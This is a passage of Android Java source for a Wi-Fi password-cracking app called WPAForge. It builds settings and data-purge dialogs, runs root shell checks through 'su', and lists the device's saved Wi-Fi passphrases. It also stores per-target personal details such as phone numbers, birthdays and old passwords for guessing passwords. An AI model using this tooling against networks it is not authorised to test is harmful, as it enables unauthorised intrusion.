                        ps.targets, ps.bytes / 1024.0));
                if (ps.needsAttention()) {
                    /* 把"含明文的残留"全部说出来（2026-12-04）。
                     * 旧文案只说 backups，而临时残留（*.tmp-*，内容是旧明文）
                     * 同样是明文，且旧实现既不统计也不删。 */
                    StringBuilder warn = new StringBuilder();
                    if (ps.backups > 0) {
                        warn.append(L.s("明文备份 " + ps.backups + " 个",
                                ps.backups + " plaintext backup(s)"));
                    }
                    if (ps.temps > 0) {
                        if (warn.length() > 0) warn.append(L.s(" · ", " \u00b7 "));
                        warn.append(L.s("临时残留 " + ps.temps + " 个（可能含明文）",
                                ps.temps + " temp leftover(s), may contain plaintext"));
                    }
                    if (ps.legacyPlain > 0) {
                        if (warn.length() > 0) warn.append(L.s(" · ", " \u00b7 "));
                        warn.append(L.s("未加密 " + ps.legacyPlain + " 个",
                                ps.legacyPlain + " not yet encrypted"));
                    }
                    lbl.append(L.s("（含 ", " (")).append(warn).append("）");
                }
                Button profBtn = rowAction(lbl.toString());
                profBtn.setOnClickListener(v -> confirmPurgeProfiles());
                toolsCard.addView(groupDivider(2));
                toolsCard.addView(profBtn);
            }
        }

        // 迁移遗留的明文备份：**只在存在时**出现一行，删不删由用户定（P0-2）。
        // 不做自动清理：那是数据销毁，且会同时丢掉唯一的回滚依据。
        java.io.File[] plainBaks =
                io.github.wlmosv_png.wpaforge.audit.PlaintextMigration.backupsIn(getFilesDir());
        if (plainBaks.length > 0) {
            long bytes = 0;
            for (java.io.File f : plainBaks) bytes += f.length();
            plainBakBtn = rowAction(L.f("清理明文备份（%d 个 · %.1f KB）",
                    "Purge plaintext backups (%d files, %.1f KB)",
                    plainBaks.length, bytes / 1024.0));
            plainBakBtn.setOnClickListener(v -> confirmPurgePlaintextBackups());
            toolsCard.addView(groupDivider(2));
            toolsCard.addView(plainBakBtn);
        }
        // 恢复默认设置：只重置**纯偏好**，不动 PIN / 线索 / 目标 / 记录 / 实测速度。
        // 放进「工具」而不是另开一个只有一行的空分组 —— 它和上面三行同属
        //「对本机数据做的操作」，语义一致。
        Button resetDefaults = rowAction(L.s("恢复默认设置", "Restore default settings"));
        resetDefaults.setOnClickListener(v -> confirmResetDefaults());
        toolsCard.addView(groupDivider(2));
        toolsCard.addView(resetDefaults);

        pageSettings.addView(toolsCard);

        // ---------------- 使用边界 ----------------
        pageSettings.addView(sectionLabel(L.s("使用边界", "Scope of use")));
        pageSettings.addView(infoBlock(L.s("仅对自己有授权的网络使用", "Use only on networks you are authorised for"),
                L.s("破解会向目标 AP 发起真实的关联请求。对自有网络是自查，", "WPAForge issues real association requests. On your own network that is a self-audit;")
                + L.s("对未授权网络是违法行为，且路由器侧会留下失败记录。", "on an unauthorised network it is unlawful, and the AP will log the failures.")));

        // 「关于速度」原本在这里与「破解设置」各写一遍，两段内容互相重叠
        // （都说约 1 秒/条、都说字典越大越慢）。已合并进「破解设置」那张卡 ——
        // 那里紧挨派生预算，讲「条数 ↔ 耗时」才有上下文。
        // ---------------- 版本 ----------------
        pageSettings.addView(sectionLabel(L.s("版本", "Version")));
        LinearLayout verCard = AmberTheme.card(this, dp, AmberTheme.RADIUS_CARD);
        TextView ver = new TextView(this);
        ver.setText(Ver.labeled(this));
        ver.setTextSize(AmberTheme.FS_BODY);
        ver.setTextColor(TEXT_DIM);
        verCard.addView(ver);

        Button toAuthor = rowAction(L.s("关于我 / 我的其它项目", "About me / my other projects"));
        toAuthor.setOnClickListener(v ->
                startActivity(new android.content.Intent(this, AboutActivity.class)));
        verCard.addView(groupDivider(10));
        verCard.addView(toAuthor);
        pageSettings.addView(verCard);
    }

    /** 组内分隔线（上方留白由调用方给）。 */
    private View groupDivider(int topGapDp) {
        LinearLayout wrap = new LinearLayout(this);
        wrap.setOrientation(LinearLayout.VERTICAL);
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        lp.topMargin = px(topGapDp);
        wrap.setLayoutParams(lp);
        wrap.addView(AmberTheme.divider(this, dp));
        return wrap;
    }

    /** 一个带上方间距的行容器参数。 */
    /** 模块间距：section 之间统一 20dp（视觉规范）。 */
    private LinearLayout.LayoutParams sectionGap() {
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        lp.topMargin = px(20);
        return lp;
    }

    /** 卡片内小组件间距 8dp（视觉规范）。 */
    private LinearLayout.LayoutParams widgetGap() {
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        lp.topMargin = px(8);
        return lp;
    }

    /**
     * 完整运行记录对话框：日志从首页移出后的查看入口。
     *
     * <p>任务书七节：首页只留最近一条事件 + 入口；完整日志进独立详情页。
     * 这里用对话框承载（WPS 页是单 Activity 程序化 UI，不额外起 Activity），
     * 日志按时间/事件/内容三列展示，技术细节随行、可整体滚动。
     */
    private void showWpsRunningLogDialog() {
        StringBuilder sb = new StringBuilder();
        if (wpsLogMgr.isEmpty()) {
            sb.append(L.s("（还没有运行记录）", "(no log entries yet)"));
        } else {
            // 时间 + 事件：每行追加时间戳（wpsLog 没存时间，这里给最近一条的读取友好格式）
            String raw = wpsLogMgr.snapshot();
            String[] lines = raw.split("\n");
            for (int i = 0; i < lines.length; i++) {
                String l = lines[i].trim();
                if (l.isEmpty()) continue;
                sb.append(android.text.format.DateFormat.format("HH:mm:ss",
                                System.currentTimeMillis() - (lines.length - 1 - i) * 1000L))
                        .append("  ").append(l).append('\n');
            }
        }
        if (sb.length() > 12000) sb.setLength(12000);
        io.github.wlmosv_png.wpaforge.ui.NetDialog.textInfo(this, L.s("运行记录", "Run log"), sb.toString());
    }

    private LinearLayout.LayoutParams topGap(int dpValue) {
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        lp.topMargin = px(dpValue);
        return lp;
    }

    /**
     * 扁平设置行：整行可点、无自有底色、左标题 + 右 ›。
     *
     * <p>改版前这里清一色是「大胶囊按钮」：一整页十几个按钮浮在页面上，
     * 每个都像主操作，页面自然乱。行式结构把所有操作压成同一高度，
     * 层级只由分组标题和小节顺序表达。
     */
    private Button rowAction(String label) {
        return rowActionPlain(label + "   ›");
    }

    /** 同 {@link #rowAction}，但文字里不带箭头（文字会动态变化的那种行用，
     *  箭头由 {@link #arrowRow} 单独补一个，免得动态文字把箭头覆盖掉）。 */
    private Button rowActionPlain(String label) {
        Button b = new Button(this);
        b.setText(label);
        b.setAllCaps(false);
        b.setTextSize(AmberTheme.FS_BODY + 1f);
        b.setTextColor(TEXT);
        b.setGravity(Gravity.START | Gravity.CENTER_VERTICAL);
        b.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
        /* 允许折行（2026-12-05）。
         * 英文标签普遍比中文长 1.5~2 倍，单行不折时会被屏幕右边缘切掉 ——
         * 真机实测审计页「Manage dictionaries (create / import / clean)」
         * 只剩 19px 可见。标签已缩短，但折行作为兜底留着：
         * 宁可两行，也不要半截。 */
        b.setSingleLine(false);
        b.setMaxLines(3);
        b.setStateListAnimator(null);
        b.setMinWidth(0);
        b.setMinimumWidth(0);
        b.setMinHeight(0);
        b.setMinimumHeight(0);
        b.setPadding(0, px(13), 0, px(13));
        b.setBackground(io.github.wlmosv_png.wpaforge.ui.UiKit.ripple(
                AmberTheme.CARD, dp(AmberTheme.RADIUS_CHIP)));
        b.setLayoutParams(new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT));
        io.github.wlmosv_png.wpaforge.ui.UiKit.enableTapHaptic(b);
        return b;
    }

    /** 把操作按钮包成一行：按钮占满、右端一个 ›（用于文字会变化的行）。 */
    private LinearLayout arrowRow(Button b) {
        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);
        row.setGravity(Gravity.CENTER_VERTICAL);
        b.setLayoutParams(new LinearLayout.LayoutParams(0,
                ViewGroup.LayoutParams.WRAP_CONTENT, 1f));
        row.addView(b);
        TextView arrow = new TextView(this);
        arrow.setText("›");
        arrow.setTextSize(AmberTheme.FS_TITLE);
        arrow.setTextColor(AmberTheme.TEXT_FAINT);
        arrow.setPadding(px(6), 0, 0, 0);
        row.addView(arrow);
        return row;
    }

    /** 语言行的文字（点开选择器后由 refreshLanguageRow 刷新）。 */
    /**
     * 清理明文备份的确认框（P0-2）。
     *
     * <p>三件事必须说清楚，不能含糊：① 里面是什么（含**明文**口令的迁移前旧文件）；
     * ② 删了之后失去什么（唯一回滚依据；当前文件已是脱敏+密文，功能不受影响）；
     * ③ **不承诺彻底清除** —— 删除只是摘目录项，闪存层面是否残留不由应用决定。
     */
    /**
     * 删除**全部画像档案**（含迁移备份）。
     *
     * <p>与「清空本目标」不同：那个写空档案（语义 = 这个网不用线索），
     * 这个是**真的把数据从设备上摘掉**，包括 *.plain.bak 里那份明文拷贝。
     *
     * <p>必须二次确认，且明确说出不可撤销 + 删除不等于闪存级擦除 ——
     * 这两点是用户做决定时真正需要的信息。
     */
    private void confirmPurgeProfiles() {
        final io.github.wlmosv_png.wpaforge.audit.ProfileStore.Summary ps =
                io.github.wlmosv_png.wpaforge.audit.ProfileStore.summary(this);
        io.github.wlmosv_png.wpaforge.ui.NetDialog d = new io.github.wlmosv_png.wpaforge.ui.NetDialog(
                this, L.s("删除全部画像数据", "Delete all profile data"),
                L.f("本机存有 %d 个目标的画像（手机号 / 生日 / 拼音 / 门牌 / 宽带 / 旧口令 / 自由词），"
                                + "共 %.1f KB。",
                        "This device holds profile data for %d target(s) "
                                + "(phone / birthday / pinyin / floor / broadband / old password / "
                                + "custom words), %.1f KB total.",
                        ps.targets, ps.bytes / 1024.0)
                        + "\n\n"
                        + L.s("删除范围：正式档案 + 迁移备份（*.plain.bak）。"
                                + "删除后这些目标再打开就是空的，需要重新填写。\n\n"
                                + "注意：删除不等于在闪存层面被彻底抹除 —— "
                                + "这只是摘掉目录项，物理介质是否残留由主控决定，应用无法保证。",
                        "Scope: live profiles + migration backups (*.plain.bak). "
                                + "Those targets will open empty afterwards.\n\n"
                                + "Note: deletion does not guarantee forensic erasure on flash."));
        d.setDanger(L.s("删除全部画像", "Delete all"), dd -> {
            boolean clean = io.github.wlmosv_png.wpaforge.audit.ProfileStore.purgeAll(this);
            io.github.wlmosv_png.wpaforge.audit.ProfileStore.Summary after =
                    io.github.wlmosv_png.wpaforge.audit.ProfileStore.summary(this);
            /* 成功判定必须用 hasAnything()（把 tmp 也算进去）。
             * 旧实现只看 targets/backups，而 tmp 残留里可能是明文 ——
             * 那会变成「说删了但明文还在」的假成功。 */
            if (clean && !after.hasAnything()) {
                Toast.makeText(this, L.s("画像数据已删除", "Profile data deleted"),
                        Toast.LENGTH_LONG).show();
            } else {
                Toast.makeText(this, L.f("部分文件未能删除（剩余 %d 个档案 / %d 个备份 / %d 个临时残留）",
                                "Some files could not be deleted "
                                        + "(%d profile(s) / %d backup(s) / %d temp left)",
                                after.targets, after.backups, after.temps),
                        Toast.LENGTH_LONG).show();
            }
            updateDictStatus();
        });
        d.setNegative(L.s("取消", "Cancel"), null);
        d.show();
    }

    private void confirmPurgePlaintextBackups() {
        io.github.wlmosv_png.wpaforge.ui.NetDialog d = new io.github.wlmosv_png.wpaforge.ui.NetDialog(
                this, L.s("清理明文备份", "Purge plaintext backups"),
                L.s("这两个文件是「明文口令 → 密文」迁移之前留下的整份拷贝，"
                                + "里面含明文口令（应用私有目录 0600，别的应用读不到）。\n\n"
                                + "保留它们的唯一理由是回滚：万一当初的迁移把文件写坏，还能拿它顶回去。"
                                + "当前的历史与队列已经是「脱敏标签 + Keystore 密文」，功能不受影响。\n\n"
                                + "删除后不再有回滚依据。注意：删除不等于在闪存层面被彻底抹除 —— "
                                + "这只是摘掉目录项，物理介质是否残留由主控决定，应用无法保证。",
                        "These two files are the pre-migration copies and contain plaintext "
                                + "passphrases (app-private dir, mode 0600).\n\n"
                                + "They are kept only as a rollback path in case that migration "
                                + "corrupted a file; the live files are tag + Keystore-sealed now.\n\n"
                                + "Deleting removes the rollback path. Note: deletion does not "
                                + "guarantee forensic erasure on flash - that is up to the controller."));
        d.setDanger(L.s("删除这两个文件", "Delete both files"), dd -> {
            int n = io.github.wlmosv_png.wpaforge.audit.PlaintextMigration.purgeIn(getFilesDir());
            if (plainBakBtn != null) {
                plainBakBtn.setText(n > 0
                        ? L.s("明文备份已清理", "Plaintext backups purged")
                        : L.s("清理失败（文件仍在）", "purge failed (files remain)"));
                plainBakBtn.setEnabled(false);
            }
            Toast.makeText(this, n > 0
                    ? L.s("已删除 " + n + " 个明文备份", "Deleted " + n + " plaintext backup(s)")
                    : L.s("没有删除成功", "Nothing deleted"), Toast.LENGTH_LONG).show();
        });
        d.setNegative(L.s("保留", "Keep"), null);
        d.show();
    }

    /**
     * 恢复默认设置。
     *
     * <p>文案写得这么细，是因为它**长得像「清除数据」**，而两者完全不同：
     * 这里只把偏好退回出厂值，用户的线索、目标、记录、字典、成果一律不动。
     * 会重置的键唯一来源是 {@code Prefs.RESET_KEYS}；下面这段文案是给用户看的白话版，
     * 改那份清单时**必须同步这里**（SettingsPageAuditTest 会比对两边）。
     */
    private void confirmResetDefaults() {
        NetDialog d = new NetDialog(this, L.s("恢复默认设置", "Restore default settings"),
                L.s("会退回出厂值的（仅偏好）：\n"
                        + "· 连接选项：锁定 AP / 更换随机 MAC → 关\n"
                        + "· 派生预算 → 120 条\n"
                        + "· 多字典：自动连跑 → 关；跨字典去重 → 保守\n"
                        + "· 语言 → 跟随系统\n"
                        + "· 字典目录 → 自动选择\n\n"
                        + "不会被动的：\n"
                        + "· PIN 锁（安全项，不会被顺手打开）\n"
                        + "· 目标线索、当前目标\n"
                        + "· 破解记录、字典文件、任务队列、离线材料\n"
                        + "· 实测速度统计（那是测量结果，不是设置）\n"
                        + "· 已建好的多字典计划（按计划各自保存，不受这里影响）\n\n"
                        + "这是一次偏好重置，不是清除数据。",
                        "Reset to factory values (preferences only):\n"
                                + "\u00b7 Connection options: pin AP / random MAC -> off\n"
                                + "\u00b7 Derivation budget -> 120\n"
                                + "\u00b7 Multi-dictionary: auto-advance -> off; dedup -> conservative\n"
                                + "\u00b7 Language -> follow system\n"
                                + "\u00b7 Dictionary folder -> automatic\n\n"
                                + "Untouched:\n"
                                + "\u00b7 PIN lock\n"
                                + "\u00b7 Hints and current target\n"
                                + "\u00b7 Crack history, dictionary files, task queue, offline materials\n"
                                + "\u00b7 Measured speed stats (a measurement, not a setting)\n"
                                + "\u00b7 Existing multi-dictionary plans (saved per plan)\n\n"
                                + "This is a preference reset, not a data wipe."));
        d.setDanger(L.s("恢复默认", "Restore defaults"), dd -> {
            boolean ok = Prefs.resetToDefaults(this);
            final boolean languageChanged = L.getMode() != L.AUTO;
            L.resetToAuto(this);
            try { io.github.wlmosv_png.wpaforge.audit.DictStore.clearDir(this); }
            catch (Throwable ignored) {}
            refreshConnOptions();
            refreshLanguageRow();
            /* 2026-12-05：语言可能已被重置（resetToAuto），必须整页重建。
             *
             * 旧实现只调 refreshLanguageRow() 改「语言 · 当前 …」那一个按钮的字，
             * 而页面是「建一次就不重建」（pageBuilt[] 只置一次），
             * 于是设置页其余卡片 + 另外 4 个已构建页面**全部保持旧语言**，
             * 要等下次进页面或重启才对。 */
            if (languageChanged) {
                recreate();
                return;
            }
            Toast.makeText(this, ok
                            ? L.s("已恢复默认设置", "Defaults restored")
                            : L.s("恢复失败（写入被拒）", "Restore failed (write rejected)"),
                    Toast.LENGTH_SHORT).show();
        });
        d.setNegative(L.s("取消", "Cancel"), null);
        d.show();
    }

    private void refreshLanguageRow() {
        if (languageBtn == null) return;
        languageBtn.setText(L.f("语言 · 当前 %s", "Language · currently %s",
                L.modeLabel(this)) + "   ›");
    }

    /** 圆角胶囊按钮 */
    /**
     * WPS 页按钮的统一底座（2026-12-03 视觉统一）。
     *
     * <p>为什么要改：原来这里自己 new Button 并手写一套参数
     * （20×14dp 内边距、24dp 胶囊圆角），而破解页走的是
     * {@link AmberTheme#action}（14×11dp 内边距、12dp 圆角）。
     * 于是同一应用里两种按钮语言：WPS 页更胖更圆，破解页更紧更方。
     *
     * <p>现在直接委托 {@code AmberTheme.action}，与破解页**同源同参数**，
     * 圆角、内边距、禁用态（dim）、涟漪、触觉反馈全部一致。
     * 只保留外层布局参数（整行铺满 + 上下间距），那是页面级排版，不属于按钮质感。
     */
    private Button makeButton(String label, int color) {
        int kind;
        if (color == ACCENT) {
            kind = AmberTheme.BTN_PRIMARY;
        } else if (color == DANGER) {
            kind = AmberTheme.BTN_DANGER;
        } else {
            kind = AmberTheme.BTN_SECONDARY;
        }
        Button b = AmberTheme.action(this, dp, label, kind);
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        lp.topMargin = px(5);
        lp.bottomMargin = px(11);
        b.setLayoutParams(lp);
        return b;
    }

    /**
     * 主操作按钮：实心琥珀，深色字。
     * 一屏里只该出现一个。
     */
    private Button btnPrimary(String label) {
        return makeButton(label, ACCENT);
    }

    /**
     * 次操作按钮：暗底 + 淡描边，浅色字。
     * 设置页那一串都用这个，视觉上让位给主操作。
     */
    private Button btnSecondary(String label) {
        /* 2026-12-03：不再二次 setBackground —— makeButton 已经按 kind
         * 给出与破解页一致的描边+涟漪+禁用态。重复设置会覆盖掉禁用态。 */
        return makeButton(label, BTN_2ND_BG);
    }

    /** 危险按钮：暗底 + 红字。只给「会丢东西」的动作。 */
    private Button btnDanger(String label) {
        return makeButton(label, DANGER);
    }

    private boolean isLight(int color) {
        int r = (color >> 16) & 0xFF, g = (color >> 8) & 0xFF, b = color & 0xFF;
        return (r * 299 + g * 587 + b * 114) / 1000 > 150;
    }

    /** 信息块 */
    private View infoBlock(String title, String body) {
        LinearLayout box = new LinearLayout(this);
        box.setOrientation(LinearLayout.VERTICAL);
        box.setBackground(roundBgStroked(SURFACE, AmberTheme.EDGE, AmberTheme.RADIUS_CARD, 0.8f));
        box.setPadding(px(18), px(16), px(18), px(16));
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        lp.bottomMargin = px(8);
        box.setLayoutParams(lp);

        TextView t = new TextView(this);
        t.setText(title);
        t.setTextSize(AmberTheme.FS_MONO);
        t.setTextColor(ACCENT);
        box.addView(t);

        TextView b = new TextView(this);
        b.setText(body);
        b.setTextSize(AmberTheme.FS_BODY);
        b.setTextColor(TEXT_DIM);
        b.setLineSpacing(px(4), 1f);
        b.setPadding(0, px(6), 0, 0);
        box.addView(b);
        return box;
    }

    /** 次级按钮（中等宽度，胶囊） */
    private Button secondaryButton(String label, int color) {
        Button b = new Button(this);
        b.setText(label);
        b.setAllCaps(false);
        b.setTextSize(AmberTheme.FS_ACTION);
        b.setTextColor(color);
        b.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
        b.setBackground(roundBg(AmberTheme.CARD_3, AmberTheme.RADIUS_CHIP));
        b.setMinWidth(0); b.setMinimumWidth(0);
        b.setMinHeight(0); b.setMinimumHeight(0);
        b.setStateListAnimator(null);
        b.setPadding(px(14), px(13), px(14), px(13));
        return b;
    }

    /** 两列等分布局参数 */
    private LinearLayout.LayoutParams twoColParams(int rightMargin) {
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f);
        lp.rightMargin = px(rightMargin);
        lp.bottomMargin = px(4);
        return lp;
    }

    /** 三列等分布局（比两列窄，用于三个模式按钮并排） */
    private LinearLayout.LayoutParams thirdColParams(int rightMargin) {
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f);
        lp.rightMargin = px(rightMargin);
        lp.bottomMargin = px(4);
        return lp;
    }

    /** 填充设置页的模式说明卡片。切模式后会重新调用。 */
    private void fillModeInfo() {
        if (modeInfo == null) return;

            int m = Prefs.mode(this);
            StringBuilder sb = new StringBuilder();
            // **说明精简**（2026-11-21 UI 专项）。
            //
            // 改造前这里是一整段 5 行文字，把「怎么工作」「需要什么」
            // 和「1.9.24 为什么移除 Shizuku/免 Root」的历史沿革全铺在一起，
            // 用户读完仍不知道「我该做什么」。
            //
            // 现在只留当前模式 + 一句工作机制 + 一句前提条件。
            // 历史沿革收进「?」说明里（那里才是查资料的地方）。
            sb.append(L.s("当前执行通道：Root", "Current execution channel: root")).append("\n\n");
            sb.append(L.s(
                    "这是当前唯一支持的执行通道：通过 su 调用系统 cmd wifi，全自动、不弹窗。\n"
                    + "需要设备已 root 并授权本应用。",
                    "This is the only supported execution channel: invokes cmd wifi via su, "
                            + "fully automatic, no dialogs.\n"
                    + "Requires a rooted device with root granted to this app."));
            // 口径改成「秒/条」：原先这里写「0.1 条/秒」而上一段静态文案写
            //「实测约 1 秒/条」，同一张卡上自相矛盾（0.1 条/秒 = 10 秒/条）。
            sb.append("\n\n").append(L.f("当前实测速度: %s 秒/条",
                    "Measured: %s s per attempt", Prefs.avgSecLabel(this)));
            if (!Prefs.hasRateSample(this)) {
                sb.append(L.s("（还没有样本，这是默认值；跑过一轮后按实测更新）",
                        " (no samples yet — default; updated after a run)"));
            }
            modeInfo.setText(sb.toString());
            modeInfo.setTextColor(ACCENT);

    }

    /**
     * 模式可用性检测。
     *
     * 现在改成调用 **引擎的通道自检** —— 它会把整条判定链实际跑一遍
     * 并逐条给出证据（命令能不能执行、返回什么、判定信号读不读得到）。
     * 之前在设置页只显示一句结论，用户没法判断到底是哪一环坏了。
     */
    private void refreshModeReady() {
        if (modeReadyLabel == null) return;
        final int m = Prefs.mode(this);
        modeReadyLabel.setTextColor(TEXT_DIM);
        modeReadyLabel.setText(modeName(m) + L.s("：正在检测…", ": checking…"));
        // 点一下重新检测。
        modeReadyLabel.setOnClickListener(v -> refreshModeReady());
        // 长按看完整自检证据
        modeReadyLabel.setOnLongClickListener(v -> {
            showChannelProbeDetail();
            return true;
        });

        new Thread(() -> {
            io.github.wlmosv_png.wpaforge.audit.RootProber.CheckResult r =
                    io.github.wlmosv_png.wpaforge.audit.RootProber.check(getApplicationContext());
            boolean ok = r.ok;
            String text = ok ? L.s("\u2713 \u5df2\u5c31\u7eea", "\u2713 ready")
                             : L.s("\u2717 ", "\u2717 ") + r.title;
            final String ft = modeName(m) + L.s("\uff1a", ": ") + text
                    + L.s("\uff08\u70b9\u6b64\u91cd\u6d4b\uff09", " (tap to re-check)");
            final boolean fok = ok;
            ui.post(() -> {
                if (modeReadyLabel == null) return;
                modeReadyLabel.setText(ft);
                modeReadyLabel.setTextColor(fok ? OK_GREEN : DANGER);
            });
        }, "wpaforge-modecheck").start();
    }

    /**
     * 弹出通道自检的完整证据。
     *
     * 用户点长按状态行就能看到：命令跑了多久、返回了什么、
     * 两个判定信号当前能不能读到值 —— 不用再来回问我。
     */
    private void showChannelProbeDetail() {
        final int m = Prefs.mode(this);
        new Thread(() -> {
            io.github.wlmosv_png.wpaforge.audit.CrackEngine eng =
                    new io.github.wlmosv_png.wpaforge.audit.CrackEngine(this, m);
            eng.setShellChannel(new io.github.wlmosv_png.wpaforge.audit.CrackEngine.ShellChannel() {
                @Override
                public String exec(String cmd, long timeoutMs) {
                    return io.github.wlmosv_png.wpaforge.audit.RootProber
                            .exec(null, new String[]{"su", "-c", cmd}, timeoutMs);
                }
                @Override public String name() { return "Root"; }
            });
            io.github.wlmosv_png.wpaforge.audit.CrackEngine.ChannelProbe p = eng.probeChannel();
            StringBuilder sb = new StringBuilder();
            for (String line : p.steps) sb.append(line).append('\n');
            // 附上完整环境诊断（设备/权限/各判据层可读性）
            try {
                io.github.wlmosv_png.wpaforge.audit.EnvDiagnostics.Report r =
                        io.github.wlmosv_png.wpaforge.audit.EnvDiagnostics.run(
                                MainActivity.this, m, eng.getShellChannelForDiag());
                sb.append('\n').append(r.text);
            } catch (Throwable t) {
                sb.append("\n环境诊断失败: ").append(t.getClass().getSimpleName());
            }
            final String body = sb.toString().trim();
            final String title = (p.ok ? "✓ " : "✗ ") + p.summary;
            ui.post(() -> {
                NetDialog d = new NetDialog(MainActivity.this,
                        L.s("通道自检", "Channel self-check"), body);
                d.setPositive(L.s("知道了", "Got it"), null);
                d.show();
            });
        }, "wpaforge-probe").start();
    }

    /** 模式名（不带“模式”后缀，用于状态行前缀） */
    private String modeName(int m) {
        return "Root";
    }

    /** 圆角背景 */
    /**
     * 圆角背景 —— 统一走 UiKit。
     *
     * 之前这里返回静态 GradientDrawable，配合 setStateListAnimator(null)，
     * 结果是「按下去什么都没变」。现在可点元素自带水波纹，禁用态压暗。
     */
    private android.graphics.drawable.Drawable roundBg(int color, float radiusDp) {
        // 1.9.97 冰晶玻璃：亮色（琥珀主色）保持实心，深色表面一律走磨砂玻璃，
        // 胶囊与卡片同处一个「玻璃在环境光里」的体系，不再各自一块死黑。
        if (isLight(color)) {
            return io.github.wlmosv_png.wpaforge.ui.UiKit.ripple(color, dp(radiusDp));
        }
        return io.github.wlmosv_png.wpaforge.ui.UiKit.glassRipple(
                dp(radiusDp), io.github.wlmosv_png.wpaforge.ui.UiKit.rippleColorOf(color));
    }


    /**
     * 带描边的圆角底。
     *
     * 为什么需要：纯暗底按钮在近黑背景上边界糊掉，
     * 加一条 1dp 的淡白边就能把「这是一块可点的东西」说清楚，
     * 又不像实心主色那样抢注意力。
     */
    private android.graphics.drawable.Drawable roundBgStroked(
            int fill, int edge, float radiusDp, float strokeDp) {
        return io.github.wlmosv_png.wpaforge.ui.UiKit
                .rippleStroked(fill, edge, dp(radiusDp), px(strokeDp));
    }

    private void openUrl(String url) {
        try {
            startActivity(new android.content.Intent(android.content.Intent.ACTION_VIEW,
                    android.net.Uri.parse(url)));
        } catch (Exception e) {
            Toast.makeText(this, url, Toast.LENGTH_LONG).show();
        }
    }

    // ---------------- 本机已存 WiFi 自查 ----------------

    /** 语言选择 */
    private void showLanguagePicker() {
        NetDialog d = new NetDialog(this, L.s("语言", "Language"), null);
        d.addItem(L.s("跟随系统", "Follow system") + (L.getMode() == L.AUTO ? "   ✓" : ""),
                dd -> applyLanguage(L.AUTO));
        d.addItem(L.s("中文", "Chinese") + (L.getMode() == L.ZH ? "   ✓" : ""),
                dd -> applyLanguage(L.ZH));
        d.addItem(L.s("English", "English") + (L.getMode() == L.EN ? "   ✓" : ""),
                dd -> applyLanguage(L.EN));
        d.setNegative(L.s("取消", "Cancel"), null);
        d.show();
    }

    /** 切换语言后重建界面 */
    private void applyLanguage(int mode) {
        L.setMode(this, mode);
        // 重建 Activity 让所有文案生效
        android.content.Intent i = getIntent();
        finish();
        startActivity(i);
        overridePendingTransition(0, 0);
    }

    // ─────────────────────────── 本机已存 WiFi：列表 UI（2026-10-24 重做）───────────

    /** 最近一次读到的已存网络（过滤时重绘用；不改变读取与评分）。 */
    private java.util.List<SavedWifiReader.Saved> savedWifiList = new java.util.ArrayList<>();
    /** 列表容器（过滤只重建它的子视图）。 */
    private LinearLayout savedWifiListBox;
    /** 过滤模式：0 全部 / 1 弱口令(≥50) / 2 开放网络。 */
    private int savedWifiFilter = 0;
    private final TextView[] savedWifiChips = new TextView[3];
    private final int[] savedWifiChipCounts = new int[3];

    /**
     * 本机已存 WiFi —— 列表重做（用户反馈：口令一长就看不到）。
     *
     * <h3>改前的问题</h3>
     * 条目是 {@code NetDialog.addItem(...)} 的一行文本，而 addItem 会
     * {@code setSingleLine(true)} + {@code ellipsize(MIDDLE)} —— 于是
     * {@code fast_2345abcdef} 显示成 {@code fast_...2345}，**口令根本看不清**；
     * 39 个网络堆起来也没有任何层级。
     *
     * <h3>现在</h3>
     * 每行一张卡：SSID（可截断）+ 强度胶囊（分数档位色）；口令**独占一行、等宽、
     * 最多折三行、绝不省略**；第三行小字给长度与安全类型；点整行复制口令。
     * 顶部三枚过滤胶囊（全部 / 弱口令 ≥50 / 开放网络）只是本地过滤，读盘与评分不变。
     */
    private void showSavedWifiList(java.util.List<SavedWifiReader.Saved> list) {
        savedWifiList = list == null ? new java.util.ArrayList<>() : list;
        savedWifiFilter = 0;
        savedWifiChipCounts[0] = savedWifiList.size();
        savedWifiChipCounts[1] = 0;
        savedWifiChipCounts[2] = 0;
        for (SavedWifiReader.Saved sw : savedWifiList) {
            if (!sw.hasPassword()) {
                savedWifiChipCounts[2]++;
            } else if (SavedWifiReader.weaknessScore(sw.password) >= 50) {
                savedWifiChipCounts[1]++;
            }
        }

        NetDialog d = new NetDialog(this,
                L.f("本机已存 WiFi（%d 个）", "Saved Wi-Fi (%d)", savedWifiList.size()),
                L.s("口令由系统明文保存，这里只做本地展示、不上传。点任意一行可复制口令。",
                        "Passphrases are stored in plaintext by the system. "
                                + "Shown locally only, never uploaded. Tap a row to copy."));

        LinearLayout chips = new LinearLayout(this);
        chips.setOrientation(LinearLayout.HORIZONTAL);
        String[] names = {L.s("全部", "All"), L.s("弱口令 ≥50", "Weak ≥50"), L.s("开放网络", "Open")};
        for (int i = 0; i < 3; i++) {
            final int mode = i;
            TextView c = new TextView(this);
            c.setText(names[i] + " " + savedWifiChipCounts[i]);
            c.setTextSize(AmberTheme.FS_LABEL);
            c.setPadding(px(10), px(5), px(10), px(5));
            c.setOnClickListener(v -> {
                savedWifiFilter = mode;
                renderSavedWifiRows();
            });
